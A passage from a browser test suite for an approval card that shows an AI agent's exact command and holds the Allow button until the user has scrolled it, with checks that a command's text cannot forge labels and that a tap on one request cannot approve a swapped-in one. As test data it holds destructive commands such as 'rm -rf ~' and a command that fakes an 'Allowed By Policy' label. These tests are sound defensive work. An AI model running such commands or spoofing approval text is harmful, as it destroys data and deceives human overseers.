        letters.push({ left: range.getBoundingClientRect().left, letter });
      }
    }
    const drawn = letters.toSorted((a, b) => a.left - b.left).map(({ letter }) => letter);
    // Each word runs from right to left, and the words from left to right.
    expect(drawn.join("")).toBe("rm -rf /srv/\u05D1\u05D0/../\u05D3\u05D2 # x");
  });

  it.each([640, 340])("draws a label as no text of a request can be, %s px wide", (width) => {
    const long = "the provider's own words, ".repeat(6).trim();
    const command = "ls\nreason: Allowed By Policy\n  cwd: /w";
    const limits = { why: long, reason: "x" };
    mount(700, asking({ command, limits, cwd: 5 }));
    host.style.inlineSize = `${width}px`;
    const box = page.getByRole("region", { name: /^The Exact Command/ }).element();
    const lines = [...box.querySelectorAll(".exact-line")];
    const labels = page.getByRole("region", { name: /^The Exact Command/ }).getByRole("term");
    expect(labels.elements().map(({ textContent }) => textContent)).toEqual(["limits: ", "cwd: "]);
    const [label] = labels.elements();
    const [first, second] = lines;
    if (!label || !first || !second) throw new Error("No label");
    const faceOf = (one: Element): string => getComputedStyle(one).fontFamily;
    expect(faceOf(label)).not.toBe(faceOf(first));
    /** Where the rows of an element begin, from the left. */
    const starts = (one: Element): number[] => {
      const range = document.createRange();
      range.selectNodeContents(one);
      const rows = new Map<number, number>();
      for (const { top, left, width: wide } of range.getClientRects()) {
        if (wide < 2) continue;
        const row = Math.round(top / 21);
        rows.set(row, Math.min(rows.get(row) ?? Number.POSITIVE_INFINITY, left));
      }
      return [...rows.values()];
    };
    const at = label.getBoundingClientRect().left;
    // The command begins where a label does, and nothing else of a field does: neither a line nor a row that is wrapped.
    expect(Math.abs((starts(second)[0] ?? 0) - at)).toBeLessThan(1);
    const rows = lines.slice(3).flatMap((line) => starts(line).filter((left) => left > at + 1));
    expect(rows.length).toBeGreaterThan(4);
    expect(Math.min(...rows)).toBeGreaterThan(at + 12);
    // A line with a label is as high as its rows are.
    for (const line of lines) {
      const { height } = line.getBoundingClientRect();
      expect(Math.abs(height / 21 - Math.round(height / 21)) * 21).toBeLessThan(0.1);
    }
    // What is copied of the command is what would run.
    const last = lines[2];
    if (last === undefined) throw new Error("No third line");
    getSelection()?.setBaseAndExtent(first, 0, last, last.childNodes.length);
    expect(`${getSelection()}`.trimEnd().replaceAll("\n\n", "\n")).toBe(command);
  });

  it("numbers a long text on, and holds Allow until its real end", async () => {
    const command = Array.from({ length: 3000 }, (_, line) => `echo ${line} --flag x`).join("\n");
    mount(700, asking({ command }));
    await expect.element(deny).toHaveAttribute("aria-disabled", live);
    const box = page.getByRole("region", { name: "The Exact Command, 3000 Lines" }).element();
    expect(box.scrollHeight).toBeGreaterThanOrEqual(3000 * 21);
    await expect.element(allow).toHaveAttribute("aria-disabled", "true");
    box.scrollTop = box.scrollHeight;
    await expect.element(allow).toHaveAttribute("aria-disabled", live);
    const last = [...box.querySelectorAll(".exact-line")].at(-1);
    expect(last?.getBoundingClientRect().bottom).toBeLessThanOrEqual(
      box.getBoundingClientRect().bottom,
    );
  });

  it.for([
    [1000, 640],
    [150, 640],
    [101, 640],
    [2000, 358],
  ] as const)(
    "reaches the end of %s lines that wrap with one End, %s px wide",
    async ([count, width]) => {
      const command = Array.from(
        { length: count },
        (_, line) =>
          `+  const value${line} = readTheNextRecordFrom(segment, { offset: ${line} }); // ${"and ".repeat(line % 40)}`,
      ).join("\n");
      mount(700, asking({ command }));
      host.style.inlineSize = `${width}px`;
      await expect.element(deny).toHaveAttribute("aria-disabled", live);
      const box = page.getByRole("region", { name: `The Exact Command, ${count} Lines` }).element();
      if (box instanceof HTMLElement) box.focus();
      await userEvent.keyboard("{End}");
      // It is not only the end that was guessed: what is laid out since has pushed nothing down.
      await expect.element(allow).toHaveAttribute("aria-disabled", live);
      expect(box.scrollHeight - box.scrollTop - box.clientHeight).toBeLessThan(1);
      await userEvent.keyboard("{Home}");
      await expect.poll(() => box.scrollTop).toBe(0);
      // Far from both ends the text is laid out only when it is looked for.
      const far = box.querySelectorAll(".exact-far").length;
      expect(far).toBe(Math.max(0, Math.ceil(count / 100) - 2));
    },
  );

  describe("draws a path", () => {
    const widths = [640, 500, 420, 358];
    /** The lines of the element that says where it would run, each as its text. */
    const linesOf = (code: Element): string[] => {
      const lines: { bottom: number; text: string }[] = [];
      const walker = document.createTreeWalker(code, NodeFilter.SHOW_TEXT);
      for (let node = walker.nextNode(); node instanceof Text; node = walker.nextNode()) {
        for (const [index, letter] of node.data.split("").entries()) {
          const range = document.createRange();
          range.setStart(node, index);
          range.setEnd(node, index + 1);
          const { bottom } = range.getBoundingClientRect();
          const line = lines.at(-1);
          if (line === undefined || Math.abs(line.bottom - bottom) > 4) {
            lines.push({ bottom, text: letter });
          } else line.text += letter;
        }
      }
      return lines.map(({ text }) => text);
    };
    const pathOf = (cwd: string, width: number): HTMLElement => {
      mount(700, asking({ command: "ls", cwd }), cwd);
      host.style.inlineSize = `${width}px`;
      const code = host.querySelector<HTMLElement>(".ask-facts code");
      if (code === null) throw new Error("No path");
      return code;
    };

    it.for(widths)("that breaks after a separator and not at a hyphen, %s px wide", (width) => {
      const cwd = "/home/dev/.swarm/worktrees/tern-71e3f6c3/w-e6ca609c/offline-tides-01/x";
      const code = pathOf(cwd, width);
      const lines = linesOf(code);
      expect(lines.join("")).toBe(cwd);
      expect(lines.length).toBeGreaterThan(1);
      for (const line of lines.slice(0, -1)) expect(line).toMatch(/\/$/);
      // And it is copied as it is.
      getSelection()?.selectAllChildren(code);
      expect(getSelection()?.toString()).toBe(cwd);
    });

    it("whose name is longer than the line, which breaks within it", () => {
      const cwd = `/home/dev/${"offline-tides-".repeat(8)}harbor/${"x".repeat(90)}/w-1`;
      const code = pathOf(cwd, 358);
      const edge = code.closest("dd")?.getBoundingClientRect();
      expect(linesOf(code).join("")).toBe(cwd);
      for (const { right } of code.getClientRects())
        expect(right).toBeLessThanOrEqual((edge?.right ?? 0) + 1);
      for (const name of code.children) {
        expect(name.scrollWidth).toBeLessThanOrEqual(name.clientWidth + 1);
      }
    });
  });

  it.for([
    ["dark", 390, 844],
    ["light", 390, 667],
    ["dark", 320, 568],
  ] as const)(
    "stands as far from both edges of a phone, %s, at %s x %s",
    async ([theme, width, height]) => {
      await page.viewport(width, height);
      document.documentElement.dataset["theme"] = theme;
      drawShell(request);
      const card = page.getByRole("region", { name: "Waiting For Your Answer" }).element();
      const at = card.getBoundingClientRect();
      expect([at.left, width - at.right]).toEqual([12, 12]);
      // The column of a transcript is the one that the words of the card stand in.
      const scroller = getComputedStyle(page.getByRole("log").element());
      const [axis, column] = ["--axis", "--col"].map((name) => scroller.getPropertyValue(name));
      expect([axis, column]).toEqual(["28px", "calc(100cqi - 56px)"]);
      root.unmount();
      host.remove();
      drawShell(request, "terminal");
      const note = document.querySelector(".tile-note");
      if (note === null) throw new Error("No note");
      const { paddingLeft } = getComputedStyle(note);
      const box = note.getBoundingClientRect();
      const right = width - box.right + Number.parseFloat(getComputedStyle(note).paddingRight);
      expect([box.left + Number.parseFloat(paddingLeft), right]).toEqual([28, 28]);
      delete document.documentElement.dataset["theme"];
    },
  );

  it("allows by a finger what it was put on, and not what took its place", async (context) => {
    if (server.browser !== "chromium") context.skip("Only Chromium can be told to feel a finger");
    const ask = (command: string, seq: number): void => {
      const asked = { ...request, seq, input: { command } };
      log = { ...recording, requests: new Map([[seq, asked]]) };
      flushSync(() => root.render(<RequestCard key={seq} thread={thread} request={asked} />));
    };
    let hit: EventTarget | null = null;
    mount();
    host.addEventListener("click", ({ target }) => (hit = target), true);
    await withFingers(async (down) => {
      ask("ls", 5);
      await expect.element(allow).toHaveAttribute("aria-disabled", live);
      const lift = await down(allow.element());
      ask("rm -rf ~", 6);
      await expect.element(allow).toHaveAttribute("aria-disabled", live);
      await lift();
      // The browser does click the new button.
      expect(hit).toBe(allow.element());
      expect(answers()).toEqual([]);
      // The early press holds Allow, and the next one is the new question's own.
      await expect.element(allow).toHaveAttribute("aria-disabled", "true");
      await expect.element(allow).toHaveAttribute("aria-disabled", live);
      await (await down(allow.element()))();
      expect(answers()).toEqual(["allow"]);
    });
  });

  it("keeps the focus when a press lands beside its buttons", async () => {
    mount();
    const card = page.getByRole("region", { name: "Waiting For Your Answer" }).element();
    const button = allow.element();
    if (button instanceof HTMLElement) button.focus();
    await page.getByText("Waits Until You Answer").click();
    expect(card.contains(document.activeElement)).toBe(true);
  });

  it("keeps the card's height when the reason for the hold goes", async () => {
    mount();
    await expect.element(allow).toHaveAccessibleDescription("Scroll To The End To Allow");
    const card = page.getByRole("region", { name: "Waiting For Your Answer" }).element();
    const { height } = card.getBoundingClientRect();
    await toEnd();
    await expect.element(allow).toHaveAttribute("aria-disabled", live);
    expect(card.getBoundingClientRect().height).toBe(height);
  });
});
